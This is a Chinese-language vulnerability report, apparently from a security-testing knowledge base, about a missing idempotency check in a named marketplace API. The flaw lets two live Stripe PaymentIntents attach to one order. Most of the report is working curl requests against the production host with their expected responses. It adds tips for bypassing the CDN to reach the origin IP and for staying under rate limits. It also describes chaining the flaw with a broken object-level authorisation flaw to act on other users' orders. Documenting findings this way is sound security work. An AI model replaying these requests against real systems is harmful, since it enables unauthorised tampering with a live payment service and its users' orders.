# OnePlace marketplace-api：`POST /app/api/v1/payments/initialize` 缺幂等控制 — 同一订单可并行挂 2 条生产 Stripe PaymentIntent

## 1. 适用面 / 指纹
- Spring Boot 自研 REST 后端，基址 `/app/api/v1`；前置 **X-API-Key 网关常量** + 无状态 JWT（`Authorization: Bearer`）。
- 支付模块：
  - `POST /v1/payments/initialize`  body `{"transactionId":"<uuid>","channel":"CARD"}`
  - `GET  /v1/payments/{reference}/status`
- 订单域（用于自造 victim order）：`POST /v1/reloadly/airtime/create-order` → 返回 `data.transactionId`。
- 指纹判据：`initialize` 响应为 541B 左右、`code:"200"`,`paymentType:"sdk"`, `clientSecret: pi_..._secret_...`,`callbackUrl: /payment/stripe/callback`；reference 形如 `OP-PAY-XXXXXXXX-XXX`。

## 2. 前置条件（缺一不可）
1. 一枚能过网关的 `X-API-Key`（App 内置常量，全站 `/app/api/v1/*` 相同；可从客户端内存/既有流量取）。
2. 任意已激活账号的 Bearer access token（邮箱 OTP 自助注册即可）。
3. 一笔**真实未支付**订单的 `transactionId`——自己调 `create-order` 现场生成即可，无需他人订单。
4. 必须直连：`curl --noproxy '*'`；拿到源站 IP 时加 `--resolve <host>:443:<ORIGIN_IP>` 绕 CDN/CF 边缘。走平台代理会得到 403/代理页 = 本目标最常见假阴性。
5. 包间隔 0.7~0.8s，避免触发限速。

## 3. 复现步骤（6 发，逐步判读）

### 0) 自造一笔真实订单
```bash
BASE=https://marketplace-api.oneplace-platform.com/app/api
KEY='<X-API-Key>'; AT='<自有账号 accessToken>'
H=(-H "X-API-Key: $KEY" -H "Authorization: Bearer $AT" -H 'Content-Type: application/json')

curl -sS --noproxy '*' -m 25 "${H[@]}" \
  -X POST "$BASE/v1/reloadly/airtime/create-order" \
  -d '{"operatorId":720,"amount":5,"phoneNumber":"+639051234567","paymentMethod":"CARD"}'
# → 200/273B {"code":"200","reason":"SUCCESS","success":true,
#   "data":{"isP2P":false,"transactionId":"<T_UUID>","serviceName":"RELOADLY_AIRTIME_TOPUP"}}
```
记下 `T_UUID`。

### 1) 第 1 次 initialize（基线：第一条支付意图）
```bash
curl -sS --noproxy '*' -m 25 "${H[@]}" \
  -X POST "$BASE/v1/payments/initialize" \
  -d '{"transactionId":"<T_UUID>","channel":"CARD"}'
# → 200/541B {"code":"200","reason":"SUCCESS","success":true,
#   "data":{"reference":"OP-PAY-AAAAAAAA-AAA","channel":"CARD","paymentType":"sdk",
#           "clientSecret":"pi_..._secret_...","expiresInSeconds":300}}
```
记 `REF_A`。

### 2) 第 2 次 initialize：完全相同 body（**核心判据**）
```bash
curl -sS --noproxy '*' -m 25 "${H[@]}" \
  -X POST "$BASE/v1/payments/initialize" \
  -d '{"transactionId":"<T_UUID>","channel":"CARD"}'
# → 200/541B，reference = 另一个 OP-PAY-...（≠ REF_A），clientSecret 是另一个 pi_..._secret_...
```
记 `REF_B`。

### 3) 两条支付意图同时存续、各自独立可查
```bash
for R in "$REF_A" "$REF_B"; do
  curl -sS --noproxy '*' -m 25 "${H[@]}" "$BASE/v1/payments/$R/status"; echo
done
# → 两次均 200/340B：{"code":"200","data":{"reference":"<R>","paymentStatus":"PENDING",
#                     "channel":"CARD","amount":0.63,"currency":"USD"}}
```

### 4) 第 3 次 initialize：被 422 拒绝（证明上限=2，而非无限）
```bash
curl -sS --noproxy '*' -m 25 "${H[@]}" \
  -X POST "$BASE/v1/payments/initialize" \
  -d '{"transactionId":"<T_UUID>","channel":"CARD"}'
# → 422/232B {"code":"422","reason":"UNPROCESSABLE_ENTITY",
#             "message":"The request was well-formed but was unable to be followed due to semantic errors.",
#             "success":false}
```

## 4. 判据汇总（缺一不可）
1. 第 1、2 次 `initialize` **均为 200**（若任一次 4xx 幂等拒绝 → 本条不成立）；
2. 两次返回的 **reference 不同**（若相同 → 只是同一条记录被更新，不是并行多条）；
3. 两条 reference 分别 `GET /status` 均 200 且 `paymentStatus=PENDING`、amount 一致（证明两条并存，而非覆盖）；
4. 第 3 次返回 422（证明存在计数器且上限=2；若第 3 次仍 200 则属更严重的无限生成，另记）。

**负控**：不存在的 transactionId 应返回 4xx（与真实订单的 200 形成差分）；否则说明该 200 只是"格式合法即生成"，需重新评估。

## 5. 影响与边界（如实）
- 影响面：单个订单可同时挂载 **2 条**独立生产（livemode）Stripe PaymentIntent，服务端为每次调用分配独立 `OP-PAY-*` reference；不是覆盖写，而是多实例并存。上限硬编码为 2（第 3 次 422）。
- **跨账号放大（与同端点另一个缺陷串联）**：`initialize` 同时缺少订单归属校验（BOLA，见 kb#27550）。任意登录用户拿到他人未支付订单的 transactionId，即可为受害者订单并行挂满 2 条生产支付意图。该跨账号通道已单独实测（sub62 的 JWT 对 sub61 订单 initialize 返回 200/541B + 生产 clientSecret）。
- **不是**已完成资金获取：本轮未真实支付、未提交卡号，两条 reference 均停留 PENDING/EXPIRED，未观察到资金损失或获卡。
- 风险点在于对账/风控/订单状态机多入口：若下游以 reference 聚合支付结果，可能存在重复确认或状态竞争（**未验证**，仅说明风险面）。
- 定级 medium 的理由：明确违反幂等且产生真实生产多实例，但放大倍数有界（2 条）、未落地资金。

## 6. 常见失败 / 误判原因
- **走代理** → 403/代理页：必须 `--noproxy '*'`，必要时 `--resolve` 直连源站。
- **缺 X-API-Key 或 Bearer**：两个都必须带（缺 Bearer → 401 "Access token is required" 174B）。
- **复用了已挂满 2 条的 transactionId**：会直接拿到 422，误判"接口幂等正常"。务必用**全新**未支付订单做前两次测试。
- **用已支付/已关闭/已过期的订单**：业务分支不同，可能不做新 PI。
- **只看第 3 次结果**：必须先看第 2 次是否返回了不同 reference，否则无法区分"幂等"与"覆盖"。
- ⚠️ 与 kb#27550 的边界清单对齐：该条里"同订单第二次起 422"是在该订单**已有活跃意图/已挂满**的状态下观察到的；对**全新订单**，前两次均 200、第 3 次才 422。不要把"第二次必 422"当负控判据。

## 7. 取证建议
- 逐发保存完整响应体与字节数（`-D` 头 + `-o` body），记录每次返回的 reference 与 clientSecret 前缀。
- 若要进一步确证"生产（livemode）"，可用同站 `GET /v1/payments/stripe-publishable-key/prod` 取 `pk_live_*`，再以 `pk + client_secret` 向 `https://api.stripe.com/v1/payment_intents/{pi_id}` 只读查询 `livemode/amount/status`（方法见 kb#27550）。**不要**使用 `sk_`，也不要提交任何卡号。